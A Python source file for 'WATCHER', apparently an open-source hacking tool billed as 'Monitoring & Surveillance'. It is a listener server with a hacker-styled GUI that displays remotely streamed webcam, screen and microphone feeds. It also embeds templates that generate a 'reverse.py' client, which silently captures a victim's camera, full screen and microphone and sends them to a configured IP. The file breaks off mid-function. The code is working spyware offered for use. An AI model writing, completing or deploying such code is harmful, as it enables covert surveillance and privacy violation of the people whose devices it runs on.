import socket
import cv2
import numpy as np
import threading
import struct
import signal
import sys
import time
import os
import subprocess
import shutil
import tkinter as tk
from PIL import Image, ImageTk

from flask import Flask, request


def banner():
   os.system("cls" if os.name == "nt" else "clear")
   GREEN = "\033[92m"
   WHITE = "\033[97m"
   RESET = "\033[0m"

   banner = f"""
   {GREEN}⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠠⠄⠈⠀⠢⡀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⢀⠦⠁⠀⠀⠀⠀⠘⠵⡀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠂⠠⠀⠀⠀⠀⣔⠏⠂⠀⠀⠀⠀⠀⠀⠊⠹⣄⠀⠀⠀⠀⠄⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠁⠀⠂⠁⠀⠀⠀⠀⠀⢠⣞⠓⠀⠠⠐⠈⠈⠈⠈⠢⢀⠀⠙⣦⠀⠀⠀⠀⠀⠂⠂⠂⠂⠂⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⢀⢀⠐⡈⢐⠁⡐⠀⠀⠀⠀⢀⠄⢂⣋⠂⠂⢀⠀⠀⠀⠀⠀⠀⠀⠀⡀⠁⠌⣅⠂⢄⠀⠀⠀⠀⡀⢀⢁⠈⠂⠐⠐⠐⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠠⠠⠀⠀⠢⠂⠄⠀⠀⠀⠔⠄⠄⠀⠀⠀⠀⠆⠀⠐⢄⠀⠀⠙⠿⣶⡦⠀⠀⢴⣶⠿⠋⠀⠀⠨⠂⠀⠕⠀⠀⠀⠀⠠⠐⠐⠔⠐⠄⠢⠂⠢⠢⠐⠄⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠁⠀⠁⠈⠌⠌⠀⠀⢀⣀⣀⠀⠀⠀⠀⡠⠔⠉⠄⠄⠄⠈⠡⠄⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⡠⠈⠀⠀⠀⠌⠡⠢⡀⠀⠀⠀⠈⠀⠨⠈⠁⠁⠰⠐⠁⠈⠈⠀⠁⠀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⡐⠄⠂⢄⠀⠀⠀⠀⠄⡀⠀⠀⠀⡠⠂⠀⢀⠃⢀⢠⢪⢂⠁⢀⡄⣄⢄⢄⢄⡄⡤⣄⡀⠀⡀⣄⢄⡄⣄⢄⣄⣀⣠⢠⡠⠀⠀⢠⢨⣂⢀⢄⢄⢄⢄⢄⢄⢄⢄⢀⡔⠠⠂⠐⠄⠂⠔⢀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠈⢄⠀⠈⠤⠀⠀⡌⠀⠡⡀⠀⠠⠂⠀⢀⠂⢀⠆⠀⠀⠈⠄⠠⣃⣀⢀⠀⠀⢀⣀⢠⢅⠂⠁⠀⡀⣀⣀⣀⢠⢺⠂⠀⠨⡀⠀⡂⠀⢐⢨⠀⠀⢀⢀⢄⢀⡀⢬⠠⠅⠀⠀⡠⠠⠠⡀⠀⢡⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠈⠄⠀⠈⢄⠎⠀⠀⠀⠨⡄⠃⠀⢠⠂⢠⠑⠀⢠⠄⠀⠨⠄⠀⠀⢐⠀⠀⡇⠀⢀⠂⠀⠄⢁⣠⢗⢤⡀⠀⠀⠅⠀⠈⠒⠑⠈⠀⢐⢐⠄⠀⠘⠂⠂⠂⡄⠀⠀⠆⠀⠈⠊⠂⠂⠁⠀⠄⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠉⠆⠀⠀⠀⠀⡔⡀⠀⠀⠀⢠⠃⢄⠃⠀⢠⠊⠈⡢⠀⠘⣂⠀⢰⠀⠀⡆⠀⠐⠄⠀⠣⡀⠙⢾⢉⠀⡀⠀⡇⠀⢠⠂⠆⠆⠀⢐⠰⠀⠀⡠⢂⠢⠒⠊⠀⠀⡃⠀⠐⡇⡄⠀⠐⢪⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠘⣀⠀⢀⡂⠀⠘⠄⠀⢠⠂⡠⠃⠀⡠⠓⠈⠈⠈⠀⠀⠀⢆⢸⠀⠀⠇⠀⠀⠑⣀⠀⠀⠉⠈⠀⠁⠈⣗⡂⠀⠰⠀⠀⠅⠀⠐⡜⡀⠀⠈⠀⠁⠁⠁⠩⡐⡂⠀⠨⡂⠈⠢⡀⠀⠑⡀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠉⠁⠀⠀⠀⠉⠉⠁⠀⠈⠁⠁⠁⠈⠁⠉⠁⠉⠉⠉⠉⠈⠉⠉⠁⠀⠀⠀⠀⠉⠉⠉⠉⠉⠉⠉⠈⠈⠉⠉⠀⠀⠉⠉⠉⠀⠉⠉⠉⠉⠈⠉⠉⠉⠀⠉⠁⠉⠀⠀⠀⠈⠉⠁⠉⠀⠀⠀⠀
{WHITE}                 --- Cyber  *  Space  *  Is  *  Our  *  Domain ---
{GREEN}
  +------------------------------------------------------------------+
  |                                                                  |
  |  Author  : Optimus07                                             |
  |  Version : V1.0                          Tool : WATCHER          |
  |  Type    : Monitoring & Surveillance                             |
  |  Github  : https://github.com/OptimusO7/Watcher                  |
  |                                                                  |
  +------------------------------------------------------------------+
        [I am not responsible for any misuse of this tool.]
                    [H@PPY H@CK1NG ;)]

{RESET}
"""
   print(banner)

stop_event = threading.Event()

def signal_handler(sig, frame):
    print("\n[!] Shutting down…")
    stop_event.set()

signal.signal(signal.SIGINT, signal_handler)
signal.signal(signal.SIGTERM, signal_handler)


# Stream receiver(TCP)
class StreamReceiver:
    def __init__(self, port, label, on_frame, decode=True):
        self.port = port
        self.label = label
        self.on_frame = on_frame
        self.decode = decode
        self._sock = None
        self._conn = None

    def recv_all(self, sock, n):
        data = b""
        while len(data) < n:
            if stop_event.is_set():
                raise ConnectionError("Stop requested.")
            chunk = sock.recv(n - len(data))
            if not chunk:
                raise ConnectionError("Socket closed.")
            data += chunk
        return data

    def run(self):
        try:
            self._sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            self._sock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
            self._sock.settimeout(1.0)
            self._sock.bind(("0.0.0.0", self.port))
            self._sock.listen(1)
            print(f"[*] {self.label} listening on port {self.port}")
        except Exception as e:
            print(f"[!] {self.label} bind error: {e}")
            return

        while not stop_event.is_set():
            try:
                conn, addr = self._sock.accept()
                conn.settimeout(2.0)
                print(f"[+] {self.label} connected from {addr}")
                self._conn = conn
                self._recv_loop(conn)
                conn.close()
                self._conn = None
                print(f"[-] {self.label} disconnected.")
            except socket.timeout:
                continue
            except Exception as e:
                if not stop_event.is_set():
                    print(f"[!] {self.label} accept error: {e}")

        if self._sock:
            self._sock.close()

    def _recv_loop(self, conn):
        while not stop_event.is_set():
            try:
                raw_len = self.recv_all(conn, 4)
                frame_len = struct.unpack(">I", raw_len)[0]
                frame_bytes = self.recv_all(conn, frame_len)
                if self.decode:
                    img = np.frombuffer(frame_bytes, dtype=np.uint8)
                    frame = cv2.imdecode(img, cv2.IMREAD_COLOR)
                    if frame is not None:
                        self.on_frame(frame)
                else:
                    
                    self.on_frame(frame_bytes)
            except socket.timeout:
                continue
            except Exception:
                break

    def stop(self):
        for obj in (self._conn, self._sock):
            if obj:
                try:
                    obj.close()
                except:
                    pass


# Audio player — plays incoming mic audio
class AudioPlayer:
    """Plays int16 mono PCM from a thread-safe ring buffer via sounddevice."""

    def __init__(self, samplerate=16000, channels=1):
        self.buffer = bytearray()
        self.lock = threading.Lock()
        self.samplerate = samplerate
        self.channels = channels
        self.stream = None
        self._started = False

    def start(self):
        if self._started:
            return
        try:
            import sounddevice as sd
        except ImportError:
            print("[!] sounddevice not installed on server. Audio playback disabled.")
            print("    Install with: pip install sounddevice")
            return
        try:
            stream = sd.OutputStream(
                samplerate=self.samplerate,
                channels=self.channels,
                dtype='int16',
                callback=self._callback,
                blocksize=1024,
            )
            stream.start()
            self.stream = stream
            self._started = True
            print(f"[*] Audio playback started ({self.samplerate} Hz, mono)")
        except Exception as e:
            print(f"[!] Audio playback failed: {e}")
            print("    (Visualization still works)")
            self.stream = None

    def _callback(self, outdata, frames, time, status):
        needed = frames * 2  
        with self.lock:
            if len(self.buffer) >= needed:
                chunk = bytes(self.buffer[:needed])
                del self.buffer[:needed]
                samples = np.frombuffer(chunk, dtype=np.int16)
                outdata[:, 0] = samples
            elif len(self.buffer) > 0:
                chunk = bytes(self.buffer)
                self.buffer.clear()
                samples = np.frombuffer(chunk, dtype=np.int16)
                n = len(samples)
                outdata[:n, 0] = samples
                outdata[n:, 0] = 0
            else:
                outdata.fill(0)

    def push(self, audio_bytes):
        with self.lock:
            self.buffer.extend(audio_bytes)
            max_size = self.samplerate * 2 * 5  
            if len(self.buffer) > max_size:
                del self.buffer[:len(self.buffer) - max_size]

    def stop(self):
        if self.stream:
            try:
                self.stream.stop()
                self.stream.close()
            except Exception:
                pass
            self.stream = None
        self._started = False


# Callback router
class CallbackRouter:
    def __init__(self):
        self.gui = None
        self.lock = threading.Lock()
        self.counts = {"webcam": 0, "screen": 0, "mic": 0}
        self.audio_player = None

    def on_webcam(self, frame):
        with self.lock:
            self.counts["webcam"] += 1
        if self.gui is not None:
            self.gui.push_webcam(frame)

    def on_screen(self, frame):
        with self.lock:
            self.counts["screen"] += 1
        if self.gui is not None:
            self.gui.push_screen(frame)

    def on_mic(self, audio_bytes):
        with self.lock:
            self.counts["mic"] += 1
        if self.audio_player is not None:
            self.audio_player.push(audio_bytes)
        if self.gui is not None:
            self.gui.push_mic(audio_bytes)

    def attach_gui(self, gui):
        self.gui = gui

    def total_frames(self):
        with self.lock:
            return sum(self.counts.values())


# GUI
BG = "#0a0a0a"
PANEL = "#111111"
GREEN = "#00ff41"
DIM = "#005514"
ACCENT = "#003300"

FONT_M = ("Courier New", 10, "bold")
FONT_S = ("Courier New", 8)

class HackerGUI:
    def __init__(self, root: tk.Tk):
        self.root = root
        root.title("// WATCHER //")
        root.configure(bg=BG)
        root.resizable(True, True)

        sw = root.winfo_screenwidth()
        sh = root.winfo_screenheight()
        w = int(sw * 0.85)
        h = int(sh * 0.85)
        x = (sw - w) // 2
        y = (sh - h) // 2
        root.geometry(f"{w}x{h}+{x}+{y}")
        root.minsize(900, 500)

        tk.Label(
            root,
            text="▓▓  SILENCE IS GOLDEN  ▓▓",
            fg=GREEN,
            bg=BG,
            font=("Courier New", 14, "bold")
        ).pack(fill="x", pady=(8, 0))

        tk.Frame(root, bg=DIM, height=1).pack(fill="x", padx=12, pady=(2, 4))

        paned = tk.PanedWindow(
            root,
            orient=tk.HORIZONTAL,
            sashwidth=6,
            bg=BG,
            bd=0,
            relief="flat",
            sashrelief="flat"
        )
        paned.pack(fill="both", expand=True, padx=8, pady=4)

        webcam_container = tk.Frame(paned, bg=BG)
        self._webcam_canvas, self._webcam_fps, self._webcam_status = self._make_panel(
            webcam_container, "[ WEBCAM FEED ]"
        )
        paned.add(webcam_container, minsize=260)

        screen_container = tk.Frame(paned, bg=BG)

        right_paned = tk.PanedWindow(
            screen_container,
            orient=tk.VERTICAL,
            sashwidth=6,
            bg=BG,
            bd=0,
            relief="flat",
            sashrelief="flat"
        )
        right_paned.pack(fill="both", expand=True)

        screen_panel_container = tk.Frame(right_paned, bg=BG)
        self._screen_canvas, self._screen_fps, self._screen_status = self._make_panel(
            screen_panel_container, "[ SCREEN MIRROR ]"
        )
        right_paned.add(screen_panel_container, minsize=200)

        mic_panel_container = tk.Frame(right_paned, bg=BG)
        self._mic_canvas, self._mic_fps, self._mic_status = self._make_panel(
            mic_panel_container, "[ MICROPHONE ]"
        )
        right_paned.add(mic_panel_container, minsize=80)

        paned.add(screen_container, minsize=500)

        root.update_idletasks()
        total_width = root.winfo_width()
        paned.sash_place(0, int(total_width * 0.24), 0)

        bar = tk.Frame(root, bg=ACCENT)
        bar.pack(fill="x", padx=8, pady=(2, 6))

        self._clock_var = tk.StringVar(value="UPTIME  00:00:00")
        tk.Label(
            bar,
            textvariable=self._clock_var,
            fg=GREEN,
            bg=ACCENT,
            font=FONT_S
        ).pack(side="left", padx=8, pady=2)

        tk.Label(
            bar,
            text="CTRL+C → SHUTDOWN",
            fg=DIM,
            bg=ACCENT,
            font=FONT_S
        ).pack(side="right", padx=8)

        self._webcam_frame = None
        self._screen_frame = None
        self._mic_audio = None
        self._lock_w = threading.Lock()
        self._lock_s = threading.Lock()
        self._lock_m = threading.Lock()
        self._w_times = []
        self._s_times = []
        self._m_times = []
        self._start = time.time()

        self._update()

    def _make_panel(self, parent, title):
        outer = tk.Frame(parent, bg=PANEL, highlightbackground=DIM, highlightthickness=1)
        outer.pack(fill="both", expand=True, padx=4, pady=4)
        outer.columnconfigure(0, weight=1)
        outer.rowconfigure(1, weight=1)

        tk.Label(outer, text=title, fg=GREEN, bg=PANEL, font=FONT_M).grid(
            row=0, column=0, pady=(6, 2)
        )

        canvas = tk.Label(outer, bg="#050505", text="WAITING FOR SIGNAL…", fg=DIM, font=FONT_M)
        canvas.grid(row=1, column=0, sticky="nsew", padx=4, pady=4)

        bottom = tk.Frame(outer, bg=PANEL)
        bottom.grid(row=2, column=0, sticky="ew", padx=6, pady=(0, 6))

        fps_var = tk.StringVar(value="FPS: --")
        tk.Label(bottom, textvariable=fps_var, fg=DIM, bg=PANEL, font=FONT_S).pack(side="left")

        status_var = tk.StringVar(value="● OFFLINE")
        tk.Label(bottom, textvariable=status_var, fg="#ff2200", bg=PANEL, font=FONT_S).pack(side="right")

        return canvas, fps_var, status_var

    def push_webcam(self, frame):
        with self._lock_w:
            self._webcam_frame = frame
        self._w_times.append(time.time())

    def push_screen(self, frame):
        with self._lock_s:
            self._screen_frame = frame
        self._s_times.append(time.time())

    def push_mic(self, audio_bytes):
        try:
            samples = np.frombuffer(audio_bytes, dtype=np.int16)
        except Exception:
            return
        with self._lock_m:
            self._mic_audio = samples
        self._m_times.append(time.time())

    def _update(self):
        now = time.time()

        with self._lock_w:
            webcam_frame = self._webcam_frame
        with self._lock_s:
            screen_frame = self._screen_frame
        with self._lock_m:
            mic_audio = self._mic_audio

        self._render(webcam_frame, self._webcam_canvas, self._webcam_fps,
                     self._webcam_status, self._w_times, now)
        self._render(screen_frame, self._screen_canvas, self._screen_fps,
                     self._screen_status, self._s_times, now)
        self._render_mic(mic_audio, self._mic_canvas, self._mic_fps,
                         self._mic_status, self._m_times, now)

        elapsed = int(now - self._start)
        h, r = divmod(elapsed, 3600)
        m, s = divmod(r, 60)
        self._clock_var.set(f"UPTIME  {h:02d}:{m:02d}:{s:02d}")

        if stop_event.is_set():
            self.root.destroy()
        else:
            self.root.after(33, self._update)

    def _render(self, frame, canvas, fps_var, status_var, times, now):
        times[:] = [t for t in times if now - t < 1.0]

        if frame is None:
            fps_var.set("FPS: --")
            status_var.set("● OFFLINE")
            canvas.configure(image="", text="WAITING FOR SIGNAL…", fg=DIM)
            return

        cw = canvas.winfo_width()
        ch = canvas.winfo_height()
        if cw < 2 or ch < 2:
            cw, ch = 320, 240

        rgb = cv2.cvtColor(frame, cv2.COLOR_BGR2RGB)
        h, w = rgb.shape[:2]
        scale = min(cw / w, ch / h)
        new_w = int(w * scale)
        new_h = int(h * scale)
        resized = cv2.resize(rgb, (new_w, new_h))

        canvas_img = np.zeros((ch, cw, 3), dtype=np.uint8)
        x_offset = (cw - new_w) // 2
        y_offset = (ch - new_h) // 2
        canvas_img[y_offset:y_offset + new_h, x_offset:x_offset + new_w] = resized

        pil = Image.fromarray(canvas_img)
        photo = ImageTk.PhotoImage(pil)
        canvas.configure(image=photo, text="")
        canvas.image = photo

        fps_var.set(f"FPS: {len(times):2d}")
        status_var.set("● LIVE")

    def _render_mic(self, audio, canvas, fps_var, status_var, times, now):
        times[:] = [t for t in times if now - t < 1.0]

        if audio is None:
            fps_var.set("AUDIO: --")
            status_var.set("● OFFLINE")
            canvas.configure(image="", text="WAITING FOR AUDIO…", fg=DIM)
            return

        cw = canvas.winfo_width()
        ch = canvas.winfo_height()
        if cw < 2 or ch < 2:
            cw, ch = 400, 80

        img = np.zeros((ch, cw, 3), dtype=np.uint8)
        img[:] = (5, 5, 5)

        n = len(audio)
        if n > 0:
            audio_f = np.abs(audio.astype(np.float32))
            peaks = np.zeros(cw, dtype=np.float32)
            for i in range(cw):
                start = i * n // cw
                end = (i + 1) * n // cw
                if end <= start:
                    end = start + 1
                end = min(end, n)
                if start < n:
                    peaks[i] = float(np.max(audio_f[start:end]))

            max_peak = float(np.max(peaks)) if np.max(peaks) > 0 else 1.0
            norm = peaks / max_peak

            mid = ch // 2
            max_bar = ch // 2 - 2
            for x in range(cw):
                bar_h = int(norm[x] * max_bar)
                if bar_h > 0:
                    color = (0, 255, 65) if norm[x] < 0.9 else (255, 65, 0)
                    img[mid - bar_h:mid + bar_h + 1, x] = color

        pil = Image.fromarray(img)
        photo = ImageTk.PhotoImage(pil)
        canvas.configure(image=photo, text="")
        canvas.image = photo

        fps_var.set(f"CHUNKS: {len(times):2d}/s")
        status_var.set("● LIVE")


# Flask HTTP server
app = Flask(__name__)
_router = None
http_port = 8000

@app.route('/webcam', methods=['POST'])
def webcam_upload():
    if _router is None:
        return "Not ready", 503
    jpeg_bytes = request.get_data()
    if not jpeg_bytes:
        return "Empty body", 400
    img = cv2.imdecode(np.frombuffer(jpeg_bytes, dtype=np.uint8), cv2.IMREAD_COLOR)
    if img is not None:
        _router.on_webcam(img)
        return "OK", 200
    return "Decode failed", 400

@app.route('/screen', methods=['POST'])
def screen_upload():
    if _router is None:
        return "Not ready", 503
    jpeg_bytes = request.get_data()
    if not jpeg_bytes:
        return "Empty body", 400
    img = cv2.imdecode(np.frombuffer(jpeg_bytes, dtype=np.uint8), cv2.IMREAD_COLOR)
    if img is not None:
        _router.on_screen(img)
        return "OK", 200
    return "Decode failed", 400

@app.route('/mic', methods=['POST'])
def mic_upload():
    if _router is None:
        return "Not ready", 503
    audio_bytes = request.get_data()
    if not audio_bytes:
        return "Empty body", 400
    _router.on_mic(audio_bytes)
    return "OK", 200

def run_flask():
    app.run(host='0.0.0.0', port=http_port, threaded=True, debug=False)


# CLI helpers
def _valid_ip(s):
    try:
        socket.inet_aton(s)
        return True
    except OSError:
        return False

def _valid_port(s):
    try:
        p = int(s)
        return 1 <= p <= 65535
    except ValueError:
        return False

def choose_protocol():
    if len(sys.argv) > 1:
        p = sys.argv[1].strip().lower()
        if p in ("tcp", "http"):
            return p
        print(f"[!] Unknown protocol '{p}'. Expected 'tcp' or 'http'.")
        sys.exit(1)

    print("\n" + "═" * 50)
    print("  SELECT PROTOCOL")
    print("═" * 50)
    print("  [1] tcp ")
    print("  [2] http")
    while True:
        c = input("  Choose [1 or 2]: ").strip()
        if c == "1":
            return "tcp"
        if c == "2":
            return "http"
        print("[!!] Enter 1 or 2.")

def collect_connection_info(protocol):
    print("\n" + "═" * 50)
    print("  CONNECTION CONFIGURATION")
    print("═" * 50)

    print("\n[*] Local IP addresses detected on this machine:")
    try:
        hostname = socket.gethostname()
        ips = socket.gethostbyname_ex(hostname)[2]
        shown = False
        for ip in ips:
            if not ip.startswith("127."):
                print(f"    - {ip}")
                shown = True
        if not shown:
            print("    (only loopback detected)")
    except Exception:
        print("    (could not detect)")

    print("\n    NOTE: this IP goes into the generated client — it is the address")
    print("          the client will connect back to. Use an IP reachable from the")
    print("          client's network (LAN IP, not 127.0.0.1).\n")

    while True:
        target_ip = input("Target IP (server IP for the client): ").strip()
        if not target_ip:
            print("[!] Cannot be empty.")
            continue
        if not _valid_ip(target_ip):
            print("[!] Invalid IPv4 address.")
            continue
        if target_ip == "0.0.0.0":
            print("[!] Warning: 0.0.0.0 is not connectable from a client.")
            cont = input("    Continue anyway? [y/N]: ").strip().lower()
            if cont != "y":
                continue
        break

    if protocol == "http":
        while True:
            port_s = input("HTTP port [8000]: ").strip() or "8000"
            if _valid_port(port_s):
                return {"target_ip": target_ip, "http_port": int(port_s)}
            print("[!] Invalid port (1–65535).")
    else:
        while True:
            wc_s = input("Webcam port [4445]: ").strip() or "4445"
            if _valid_port(wc_s):
                break
            print("[!] Invalid port (1–65535).")
        while True:
            sc_s = input("Screen port [4446]: ").strip() or "4446"
            if _valid_port(sc_s):
                break
            print("[!] Invalid port (1–65535).")
        while True:
            mc_s = input("Mic port [4447] (0 to disable): ").strip() or "4447"
            if mc_s == "0" or _valid_port(mc_s):
                break
            print("[!] Invalid port (1–65535) or 0 to disable.")
        return {
            "target_ip": target_ip,
            "webcam_port": int(wc_s),
            "screen_port": int(sc_s),
            "mic_port": int(mc_s),
        }

def confirm_config(protocol, cfg):
    print("\n" + "═" * 50)
    print("  CONFIGURATION SUMMARY")
    print("═" * 50)
    print(f"  Protocol      : {protocol.upper()}")
    print(f"  Target IP     : {cfg['target_ip']}")
    if protocol == "http":
        print(f"  HTTP Port     : {cfg['http_port']}")
    else:
        print(f"  Webcam Port   : {cfg['webcam_port']}")
        print(f"  Screen Port   : {cfg['screen_port']}")
        print(f"  Mic Port      : {cfg['mic_port'] if cfg['mic_port'] > 0 else '(disabled)'}")
    print("═" * 50)
    ans = input("\n  Proceed? [Y/n]: ").strip().lower()
    return ans in ("", "y", "yes")


# Client templates
REVERSE_HTTP_TEMPLATE = '''# reverse.py – generated by server.py (HTTP mode)
import requests
import cv2
import numpy as np
import threading
import time
import mss


class Client:
    def __init__(self, server_url):
        self.server_url = server_url.rstrip('/')
        self.session = requests.Session()
        self.running = True

    def send_frame(self, endpoint, jpeg_bytes, content_type="image/jpeg"):
        try:
            resp = self.session.post(
                f"{self.server_url}/{endpoint}",
                data=jpeg_bytes,
                headers={"Content-Type": content_type},
                timeout=0.5
            )
            return resp.ok
        except Exception:
            return False

    def webcam_loop(self):
        cap = cv2.VideoCapture(0)
        if not cap.isOpened():
            print("[!] Webcam not available")
            return
        try:
            while self.running:
                ret, frame = cap.read()
                if not ret:
                    continue
                success, buf = cv2.imencode(".jpg", frame, [cv2.IMWRITE_JPEG_QUALITY, 50])
                if success:
                    self.send_frame("webcam", buf.tobytes())
                time.sleep(0.03)
        finally:
            cap.release()

    def screen_loop(self):
        with mss.mss() as sct:
            monitor = sct.monitors[1]
            while self.running:
                screenshot = sct.grab(monitor)
                frame = np.array(screenshot)
                frame = cv2.cvtColor(frame, cv2.COLOR_BGRA2BGR)
                frame = cv2.resize(frame, (1280, 720), interpolation=cv2.INTER_LINEAR)
                success, buf = cv2.imencode(".jpg", frame, [cv2.IMWRITE_JPEG_QUALITY, 40])
                if success:
                    self.send_frame("screen", buf.tobytes())
                time.sleep(1/15)

    def mic_loop(self):
        try:
            import sounddevice as sd
        except ImportError:
            print("[!] sounddevice not installed (pip install sounddevice). Mic disabled.")
            return

        def callback(indata, frames, time_info, status):
            if status:
                pass
            try:
                audio_bytes = indata.astype(np.int16).tobytes()
                self.send_frame("mic", audio_bytes, content_type="application/octet-stream")
            except Exception:
                pass

        try:
            with sd.InputStream(samplerate=16000, blocksize=1024, channels=1,
                                dtype='int16', callback=callback):
                while self.running:
                    time.sleep(0.1)
        except Exception as e:
            print(f"[!] Mic stream error: {e}")

    def start(self):
        threads = [
            threading.Thread(target=self.webcam_loop, daemon=True),
            threading.Thread(target=self.screen_loop, daemon=True),
            threading.Thread(target=self.mic_loop, daemon=True),
        ]
        for t in threads:
            t.start()
        try:
            while self.running:
                time.sleep(0.5)
        except KeyboardInterrupt:
            print("\\n[!] Shutting down...")
        finally:
            self.running = False
            self.session.close()


if __name__ == "__main__":
    client = Client("http://__TARGET_IP__:__PORT__")
    client.start()
'''

REVERSE_TCP_TEMPLATE = '''# reverse.py – generated by server.py (TCP mode)
import socket
import cv2
import numpy as np
import threading
import struct
import time
import mss


class Client:
    def __init__(self, host, webcam_port, screen_port, mic_port=0):
        self.host = host
        self.webcam_port = webcam_port
        self.screen_port = screen_port
        self.mic_port = mic_port
        self.webcam_socket = None
        self.screen_socket = None
        self.mic_socket = None
        self.running = True

    def _connect_with_retry(self, port, label, max_attempts=None):
        attempt = 0
        while self.running:
            attempt += 1
            if max_attempts and attempt > max_attempts:
                print(f"[!] {label}: giving up after {max_attempts} attempts.")
                return None
            try:
                sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                sock.settimeout(3)
                sock.connect((self.host, port))
                sock.settimeout(None)
                print(f"[+] Connected to {label} server (port {port}).")
                return sock
            except Exception as e:
                if attempt <= 3:
                    print(f"[!] {label} connect attempt {attempt} failed: {e}")
                time.sleep(2)
        return None

    def connect(self):
        results = {"webcam": None, "screen": None, "mic": None}

        def do_connect(key, port, max_attempts=None):
            results[key] = self._connect_with_retry(port, key, max_attempts)

        threads = [
            threading.Thread(target=do_connect,
                             args=("webcam", self.webcam_port), daemon=True),
            threading.Thread(target=do_connect,
                             args=("screen", self.screen_port), daemon=True),
        ]
        if self.mic_port > 0:
            threads.append(
                threading.Thread(target=do_connect,
                                 args=("mic", self.mic_port), daemon=True)
            )
        for t in threads:
            t.start()
        for t in threads:
            t.join()

        self.webcam_socket = results["webcam"]
        self.screen_socket = results["screen"]
        self.mic_socket = results["mic"]

    def send_frame(self, sock, frame_bytes):
        sock.sendall(struct.pack(">I", len(frame_bytes)))
        sock.sendall(frame_bytes)

    def webcam_loop(self):
        if not self.webcam_socket:
            print("[!] Webcam socket unavailable — skipping.")
            return
        cap = cv2.VideoCapture(0)
        if not cap.isOpened():
            print("[!] Could not open webcam.")
            return
        try:
            while self.running:
                ret, frame = cap.read()
                if not ret:
                    time.sleep(0.05)
                    continue
                success, buf = cv2.imencode(".jpg", frame, [cv2.IMWRITE_JPEG_QUALITY, 50])
                if success:
                    self.send_frame(self.webcam_socket, buf.tobytes())
        except Exception as e:
            print(f"[!] Webcam stream error: {e}")
        finally:
            cap.release()

    def screen_loop(self):
        if not self.screen_socket:
            print("[!] Screen mirror socket unavailable — skipping.")
            return
        try:
            with mss.mss() as sct:
                monitor = sct.monitors[1]
                while self.running:
                    screenshot = sct.grab(monitor)
                    frame = np.array(screenshot)
                    frame = cv2.cvtColor(frame, cv2.COLOR_BGRA2BGR)
                    frame = cv2.resize(frame, (1280, 720), interpolation=cv2.INTER_LINEAR)
                    success, buf = cv2.imencode(".jpg", frame, [cv2.IMWRITE_JPEG_QUALITY, 40])
                    if success:
                        self.send_frame(self.screen_socket, buf.tobytes())
                    time.sleep(1/15)
        except Exception as e:
            print(f"[!] Screen mirror error: {e}")

    def mic_loop(self):
        if self.mic_port <= 0:
            return
        if not self.mic_socket:
            print("[!] Mic socket unavailable — skipping.")
            return
        try:
            import sounddevice as sd
        except ImportError:
            print("[!] sounddevice not installed (pip install sounddevice). Mic disabled.")
            return

        def callback(indata, frames, time_info, status):
            if status:
                pass
            try:
                audio_bytes = indata.astype(np.int16).tobytes()
                self.send_frame(self.mic_socket, audio_bytes)
            except Exception:
                pass

        try:
            with sd.InputStream(samplerate=16000, blocksize=1024, channels=1,
                                dtype='int16', callback=callback):
                while self.running:
                    time.sleep(0.1)
        except Exception as e:
            print(f"[!] Mic stream error: {e}")

    def start(self):
        self.connect()
        if not self.webcam_socket and not self.screen_socket:
            print("[!] Could not connect to any server. Is the server running?")
            return
        threads = [
            threading.Thread(target=self.webcam_loop, daemon=True),
            threading.Thread(target=self.screen_loop, daemon=True),
        ]
        if self.mic_port > 0:
            threads.append(threading.Thread(target=self.mic_loop, daemon=True))
        for t in threads:
            t.start()
        try:
            while self.running:
                time.sleep(0.5)
        except KeyboardInterrupt:
            print("\\n[!] Shutting down client…")
        finally:
            self.close()

    def close(self):
        self.running = False
        for sock in (self.webcam_socket, self.screen_socket, self.mic_socket):
            if sock:
                try:
                    sock.close()
                except Exception:
                    pass
        print("[*] Client stopped.")


if __name__ == "__main__":
    client = Client("__TARGET_IP__", __WEBCAM_PORT__, __SCREEN_PORT__, __MIC_PORT__)
    client.start()
'''

# Generate reverse.py
def generate_reverse_py(protocol, cfg):
    if protocol == "http":
        content = (REVERSE_HTTP_TEMPLATE
                   .replace("__TARGET_IP__", cfg["target_ip"])
                   .replace("__PORT__", str(cfg["http_port"])))
    else:
